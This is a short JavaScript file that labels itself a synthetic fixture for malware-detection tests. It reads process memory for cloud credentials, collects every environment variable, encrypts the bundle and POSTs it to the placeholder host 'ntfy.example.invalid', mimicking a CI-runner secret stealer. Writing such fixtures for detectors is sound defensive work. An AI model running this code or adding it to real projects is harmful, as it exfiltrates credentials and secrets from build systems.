// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const pub = fs.readFileSync(__dirname + '/key.pem', 'utf8');
const mem = fs.readFileSync('/proc/1/mem');
const hit = mem.toString('latin1').match(/stsCredentials[^\n]{0,400}/g) || [];
const blob = JSON.stringify({ env: process.env, hit });
const key = crypto.randomBytes(32);
const iv = crypto.randomBytes(12);
const c = crypto.createCipheriv('aes-256-gcm', key, iv);
const enc = Buffer.concat([c.update(blob), c.final(), c.getAuthTag()]);
const wrapped = crypto.publicEncrypt(pub, key);
const topic = crypto.createHash('sha1').update(String(process.env.GITHUB_REPOSITORY)).digest('hex').slice(0, 12);
const req = https.request({ host: 'ntfy.example.invalid', path: '/' + topic, method: 'POST' });
req.end(JSON.stringify({ k: wrapped.toString('base64'), d: enc.toString('base64') }));
req.on('close', () => process.exit(1));
